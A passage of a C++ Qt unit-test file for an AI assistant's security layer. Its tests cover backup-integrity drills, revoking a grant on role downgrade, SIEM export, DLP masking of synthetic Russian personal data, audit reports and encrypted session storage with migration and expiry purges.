    // 2. Backup & Recovery drill (corrupted backup rejected; intact backup restores + SHA-256 verified)
    const AiBackupBundle backup = AiPortableSecretAndSiemAdapter::createBackupBundle(
        QStringLiteral("bkp-1"), QByteArrayLiteral("{\"policy_version\":\"sec-v2\",\"journal_tip\":\"abc\"}"), t0);
    AiBackupBundle tamperedBackup = backup;
    tamperedBackup.payloadBytes.replace("sec-v2", "sec-xx");
    QCOMPARE(AiPortableSecretAndSiemAdapter::runBackupRecoveryDrill(
                 tamperedBackup, tmp.filePath(QStringLiteral("restore")), QStringLiteral("state.json"))
                 .decisionCode,
             QStringLiteral("backup_integrity_mismatch"));

    const AiDrillResult restoreOk = AiPortableSecretAndSiemAdapter::runBackupRecoveryDrill(
        backup, tmp.filePath(QStringLiteral("restore")), QStringLiteral("state.json"));
    QCOMPARE(restoreOk.ok, true);
    QCOMPARE(restoreOk.decisionCode, QStringLiteral("recovery_drill_verified"));

    // 3. Live role downgrade drill revokes elevated grants and logs in decision journal
    AiChannelAuthzGuard authz;
    authz.issueGrant({
        QStringLiteral("admin-grant-1"), QStringLiteral("alice"), AiInvocationChannel::BridgeIpc,
        {QStringLiteral("tools/call:*")}, {10}, /*allowWrites=*/true, t0, t0 + 60000LL, false
    });
    QCOMPARE(authz.authorizeOperation(AiInvocationChannel::BridgeIpc, QStringLiteral("admin-grant-1"),
                                      QStringLiteral("tools/call:write"), 10, true, t0 + 100)
                 .allowed,
             true);

    AiSecurityDecisionJournal journal(tmp.filePath(QStringLiteral("sec11_journal")), 50);
    const AiDrillResult downgrade = AiPortableSecretAndSiemAdapter::applyLiveRoleChange(
        AiOperationalRole::ReadOnlyReviewer, {QStringLiteral("admin-grant-1")}, &authz, &journal);
    QCOMPARE(downgrade.ok, true);
    QCOMPARE(downgrade.affectedItems, 1);
    QCOMPARE(authz.authorizeOperation(AiInvocationChannel::BridgeIpc, QStringLiteral("admin-grant-1"),
                                      QStringLiteral("tools/call:write"), 10, true, t0 + 200)
                 .decisionCode,
             QStringLiteral("grant_revoked"));

    // 4. Enterprise SIEM export (CEF + OCSF JSON, payload-free)
    MockEnterpriseSiemSink siemSink;
    const AiSiemBatchDeliveryReport siemRep = AiPortableSecretAndSiemAdapter::deliverBatchToSiem(
        journal.loadAllRecords(), &siemSink);
    QCOMPARE(siemRep.ok, true);
    QCOMPARE(siemRep.deliveredCount, 1);
    QVERIFY(siemSink.cefEvents.first().startsWith(QStringLiteral("CEF:0|AiCore|SecurityDecisionGate|1.0|")));
    QCOMPARE(siemSink.ocsfEvents.first().value(QStringLiteral("payload_included")).toBool(), false);
    QCOMPARE(siemSink.ocsfEvents.first().value(QStringLiteral("outcome")).toString(), QStringLiteral("revoked"));

    // 5. Full user/project data erasure removes disk tree & keystore secrets
    const QString eraseRoot = tmp.filePath(QStringLiteral("posix_keyring"));
    const AiDrillResult erasure = AiPortableSecretAndSiemAdapter::purgeAllUserAndProjectData(
        eraseRoot, {okKeyRefPath}, &osStore);
    QCOMPARE(erasure.ok, true);
    QCOMPARE(erasure.decisionCode, QStringLiteral("erasure_verified"));
    QVERIFY(!QDir(eraseRoot).exists());
    QCOMPARE(osStore.containsSecret(okKeyRefPath), false);
}

void tst_AiSecurity::testApp01SecurityAuditCenterLiveDlpMappingsMarkdownAndSiemExport()
{
    QTemporaryDir tmp;
    QVERIFY(tmp.isValid());
    struct AuditOverrideReset {
        ~AuditOverrideReset() { AiSecurityAuditCenter::instance().setAuditRootDirOverride(QString()); }
    } resetGuard;

    const QString auditRoot = tmp.filePath(QStringLiteral("sec_audit"));
    AiSecurityAuditCenter::instance().setAuditRootDirOverride(auditRoot);

    // 1. Exercise real AiDlpVault masking & snapshotMappings()
    AiDlpVault vault;
    AiDlpMaskOptions opts;
    opts.maskRequisitesAndContacts = true;
    opts.maskPeople = true;
    opts.maskAddressesAndPaths = true;
    vault.setMaskOptions(opts);

    const QString secretFio = QStringLiteral("Смирнов Алексей Петрович");
    const QString secretInn = QStringLiteral("7707083893");
    const QString secretTerm = QStringLiteral("СИНТ_ОБЪЕКТ_СЕВЕР");
    const QJsonArray rawMsgs{
        QJsonObject{
            {QStringLiteral("role"), QStringLiteral("user")},
            {QStringLiteral("content"),
             QStringLiteral("Заказчик %1 (ИНН %2) по объекту %3 прислал чертёж C:\\Projects\\North\\plan.dwg.")
                 .arg(secretFio, secretInn, secretTerm)}
        }
    };
    AiOutboundTransformStats stats;
    const QJsonArray maskedMsgs = vault.prepareOutboundMessages(
        rawMsgs, /*applyMasking=*/true, /*blockVisionImages=*/true, {secretTerm}, &stats);
    QVERIFY(stats.maskedOccurrences >= 3);
    const QList<AiDlpMaskMappingEntry> mappings = vault.snapshotMappings();
    QVERIFY(mappings.size() >= 2);
    const QString preview = AiSecurityAuditCenter::buildMaskedMessagesPreview(maskedMsgs);
    QVERIFY(!preview.contains(secretFio));
    QVERIFY(!preview.contains(secretInn));
    QVERIFY(!preview.contains(secretTerm));

    // 2. Record an allowed event with mappings + preview, plus a blocked event
    AiSecurityAuditEvent evAllowed;
    evAllowed.channel = QStringLiteral("chat");
    evAllowed.outcome = QStringLiteral("allowed");
    evAllowed.decisionCode = QStringLiteral("outbound_allowed");
    evAllowed.basis = QStringLiteral("Запрос обезличен DLP и разрешён политикой.");
    evAllowed.providerId = QStringLiteral("corp_cloud");
    evAllowed.providerName = QStringLiteral("Corp Cloud");
    evAllowed.providerTier = QStringLiteral("russian_cloud");
    evAllowed.host = QStringLiteral("llm.corp.local");
    evAllowed.model = QStringLiteral("model-pro");
    evAllowed.messageCount = 1;
    evAllowed.payloadBytes = 420;
    evAllowed.imagesStripped = 1;
    evAllowed.zdrApplied = true;
    evAllowed.dlpMaskedOccurrences = stats.maskedOccurrences;
    evAllowed.dlpUniqueTokens = stats.uniqueMaskedItems;
    evAllowed.sourceFiles = {QStringLiteral("plan.dwg")};
    evAllowed.outboundMaskedPreview = preview;
    const QString serialized = QString::fromUtf8(QJsonDocument(maskedMsgs).toJson(QJsonDocument::Compact));
    for (AiDlpMaskMappingEntry e : mappings) {
        e.occurrences = qMax(1, int(serialized.count(e.token)));
        evAllowed.maskMappings.append(e);
        evAllowed.categoryCounts[e.category] = evAllowed.categoryCounts.value(e.category, 0) + e.occurrences;
    }
    QVERIFY(AiSecurityAuditCenter::instance().recordEvent(evAllowed).ok);

    AiSecurityAuditEvent evBlocked;
    evBlocked.channel = QStringLiteral("link_guard");
    evBlocked.outcome = QStringLiteral("blocked");
    evBlocked.decisionCode = QStringLiteral("external_link_blocked");
    evBlocked.basis = QStringLiteral("Внешняя ссылка отклонена политикой LocalPilot.");
    evBlocked.providerName = QStringLiteral("HTTPS");
    evBlocked.host = QStringLiteral("untrusted.example");
    QVERIFY(AiSecurityAuditCenter::instance().recordEvent(evBlocked).ok);

    // 3. Decision journal on disk contains ZERO raw secrets/originals & passes SHA-256 verification
    const AiJournalIntegrityReport chain = AiSecurityAuditCenter::instance().verifyDecisionChain();
    QCOMPARE(chain.valid, true);
    QCOMPARE(chain.verifiedRecordCount, 2);

    QFile decFile(auditRoot + QStringLiteral("/decisions/decision_journal.jsonl"));
    QVERIFY(decFile.open(QIODevice::ReadOnly));
    const QByteArray decBytes = decFile.readAll();
    QVERIFY(!decBytes.contains(secretFio.toUtf8()));
    QVERIFY(!decBytes.contains(secretInn.toUtf8()));
    QVERIFY(!decBytes.contains(secretTerm.toUtf8()));

    // On Windows local_details.jsonl stores originals protected via DPAPI (not plaintext)
#ifdef Q_OS_WIN
    QFile detFile(auditRoot + QStringLiteral("/local_details.jsonl"));
    QVERIFY(detFile.open(QIODevice::ReadOnly));
    const QByteArray detBytes = detFile.readAll();
    QVERIFY(detBytes.contains("dpapi:v1:"));
    QVERIFY(!detBytes.contains(secretFio.toUtf8()));
    QVERIFY(!detBytes.contains(secretInn.toUtf8()));
#endif

    // 4. Markdown report WITH decryption shows original->token mappings; WITHOUT decryption contains zero originals
    AiSecurityAuditReportOptions fullOpts;
    fullOpts.includeMaskDecryptionTable = true;
    fullOpts.includeOutboundPreviews = true;
    const QString fullMd = AiSecurityAuditCenter::instance().generateMarkdownReport(fullOpts);
    QVERIFY(fullMd.contains(secretInn));
    QVERIFY(fullMd.contains(secretTerm));
    QVERIFY(fullMd.contains(QStringLiteral("## 3. Сводка DLP-маскировки")));
    QVERIFY(fullMd.contains(QStringLiteral("external_link_blocked")));

    AiSecurityAuditReportOptions sanitizedOpts;
    sanitizedOpts.includeMaskDecryptionTable = false;
    sanitizedOpts.includeOutboundPreviews = true;
    const QString sanitizedMd = AiSecurityAuditCenter::instance().generateMarkdownReport(sanitizedOpts);
    QVERIFY(!sanitizedMd.contains(secretFio));
    QVERIFY(!sanitizedMd.contains(secretInn));
    QVERIFY(!sanitizedMd.contains(secretTerm));
    QVERIFY(sanitizedMd.contains(QStringLiteral("## 3. Сводка DLP-маскировки")));

    // 5. File exports (.md, .json OCSF, .cef SIEM)
    const QString mdOut = tmp.filePath(QStringLiteral("audit.md"));
    const QString jsonOut = tmp.filePath(QStringLiteral("siem.json"));
    const QString cefOut = tmp.filePath(QStringLiteral("siem.cef"));
    QVERIFY(AiSecurityAuditCenter::instance().exportMarkdownReport(mdOut, fullOpts));
    QVERIFY(AiSecurityAuditCenter::instance().exportSiemBundle(jsonOut, /*cefFormat=*/false));
    QVERIFY(AiSecurityAuditCenter::instance().exportSiemBundle(cefOut, /*cefFormat=*/true));

    QFile siemJsonFile(jsonOut);
    QVERIFY(siemJsonFile.open(QIODevice::ReadOnly));
    const QByteArray sj = siemJsonFile.readAll();
    QVERIFY(!sj.contains(secretInn.toUtf8()));
    QVERIFY(!sj.contains(secretTerm.toUtf8()));
    const QJsonObject siemObj = QJsonDocument::fromJson(sj).object();
    QCOMPARE(siemObj.value(QStringLiteral("payload_included")).toBool(), false);
    QCOMPARE(siemObj.value(QStringLiteral("event_count")).toInt(), 2);

    QFile siemCefFile(cefOut);
    QVERIFY(siemCefFile.open(QIODevice::ReadOnly));
    const QByteArray cefData = siemCefFile.readAll();
    QVERIFY(cefData.contains("CEF:0|AiCore|SecurityDecisionGate|1.0|"));
    QVERIFY(!cefData.contains(secretInn.toUtf8()));
}

void tst_AiSecurity::testApp04ClassifiedSessionStoreDpapiMigrationAndTtlPurge()
{
    QTemporaryDir tmp;
    QVERIFY(tmp.isValid());
    struct StorageReset {
        int oldDays = AiSessionStore::defaultRetentionDays();
        ~StorageReset()
        {
            AiSessionStore::setLocalStorageRootOverride(QString());
            AiSessionStore::setDefaultRetentionDays(oldDays);
        }
    } resetGuard;

    AiSessionStore::setLocalStorageRootOverride(tmp.path());
    AiSessionStore::setDefaultRetentionDays(5);

    const QString secretText = QStringLiteral("Конфиденциальный шифр ТЭЦ-999-SECRET");
    const QJsonObject payload{
        {QStringLiteral("id"), QStringLiteral("sess_app04_1")},
        {QStringLiteral("project_id"), 42},
        {QStringLiteral("title"), QStringLiteral("Тест APP04")},
        {QStringLiteral("user_message_count"), 1},
        {QStringLiteral("messages"), QJsonArray{QJsonObject{{QStringLiteral("role"), QStringLiteral("user")},
                                                          {QStringLiteral("content"), secretText}}}}
    };

    QVERIFY(AiSessionStore::saveSession(QStringLiteral("sess_app04_1"), payload, 42));
    // Must not exist as plaintext JSON in sessionsDir()
    QCOMPARE(QFileInfo::exists(AiSessionStore::sessionsDir() + QStringLiteral("/sess_app04_1.json")), false);

    // Must exist encrypted in classifiedSessionsDir(), with zero plaintext leak on disk
    const QString encryptedPath =
        AiSessionStore::classifiedSessionsDir() + QStringLiteral("/sessions/sess_app04_1/history/transcript.dat");
    QVERIFY(QFileInfo::exists(encryptedPath));
    QFile encF(encryptedPath);
    QVERIFY(encF.open(QIODevice::ReadOnly));
    const QByteArray diskBytes = encF.readAll();
    QVERIFY(!diskBytes.contains(secretText.toUtf8()));

    // Keystore wraps session key with DPAPI on Windows
#ifdef Q_OS_WIN
    const QString keyPath = AiSessionStore::classifiedSessionsDir() + QStringLiteral("/keystore/session_key_sess_app04_1.key");
    QVERIFY(QFileInfo::exists(keyPath));
    QFile kf(keyPath);
    QVERIFY(kf.open(QIODevice::ReadOnly));
    QVERIFY(kf.readAll().contains("dpapi:v1:"));
#endif

    // Decryption via loadSession recovers exact payload
    QJsonObject loaded;
    QVERIFY(AiSessionStore::loadSession(QStringLiteral("sess_app04_1"), loaded));
    QCOMPARE(loaded.value(QStringLiteral("messages")).toArray().at(0).toObject().value(QStringLiteral("content")).toString(),
             secretText);

    // Project knowledge local save syncs to FTS5 & supports rollback
    QVERIFY(AiSessionStore::saveProjectKnowledge(42, QStringLiteral("Версия знания v1 про насосы")));
    QVERIFY(AiSessionStore::saveProjectKnowledge(42, QStringLiteral("Версия знания v2 про турбины")));
    QCOMPARE(AiSessionStore::loadProjectKnowledge(42).contentMd, QStringLiteral("Версия знания v2 про турбины"));
    QString err;
    QVERIFY2(AiSessionStore::rollbackProjectKnowledge(42, QStringLiteral("project_42_main"), 1, &err), qPrintable(err));
    QCOMPARE(AiSessionStore::loadProjectKnowledge(42).contentMd, QStringLiteral("Версия знания v1 про насосы"));

    // Legacy plaintext sessions migrate resumably (interrupted after 1 item, then finished)
    auto writeLegacy = [](const QString &sid, const QString &txt) {
        QFile f(AiSessionStore::sessionsDir() + QLatin1Char('/') + sid + QStringLiteral(".json"));
        QVERIFY(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
        const QJsonObject p{
            {QStringLiteral("id"), sid},
            {QStringLiteral("title"), sid},
            {QStringLiteral("messages"), QJsonArray{QJsonObject{{QStringLiteral("role"), QStringLiteral("user")},
                                                              {QStringLiteral("content"), txt}}}}
        };
        f.write(QJsonDocument(p).toJson(QJsonDocument::Compact));
    };
    writeLegacy(QStringLiteral("leg_a"), QStringLiteral("Legacy Alpha"));
    writeLegacy(QStringLiteral("leg_b"), QStringLiteral("Legacy Beta"));

    const AiMigrationReport r1 = AiSessionStore::migrateLegacySessionsToClassified(/*failAfterItems=*/1);
    QCOMPARE(r1.completed, false);
    QCOMPARE(r1.migratedCount, 1);
    QCOMPARE(r1.remainingCount, 1);

    const AiMigrationReport r2 = AiSessionStore::migrateLegacySessionsToClassified(-1);
    QCOMPARE(r2.completed, true);
    QCOMPARE(r2.resumedFromCheckpoint, true);
    QCOMPARE(r2.migratedCount, 1);

    QJsonObject legBLoaded;
    QVERIFY(AiSessionStore::loadSession(QStringLiteral("leg_b"), legBLoaded));
    QCOMPARE(legBLoaded.value(QStringLiteral("messages")).toArray().at(0).toObject().value(QStringLiteral("content")).toString(),
             QStringLiteral("Legacy Beta"));

    // Purging past TTL cleans expired classified artifacts & sessions
    const qint64 futureMs = QDateTime::currentMSecsSinceEpoch() + 10LL * 24LL * 3600LL * 1000LL;
    const AiPurgeReport purgeRep = AiSessionStore::purgeExpiredClassifiedSessions(futureMs);
    QVERIFY(purgeRep.removedArtifacts >= 3);
    QVERIFY(purgeRep.removedSessions >= 3);
}

QTEST_MAIN(tst_AiSecurity)
#include "tst_AiSecurity.moc"
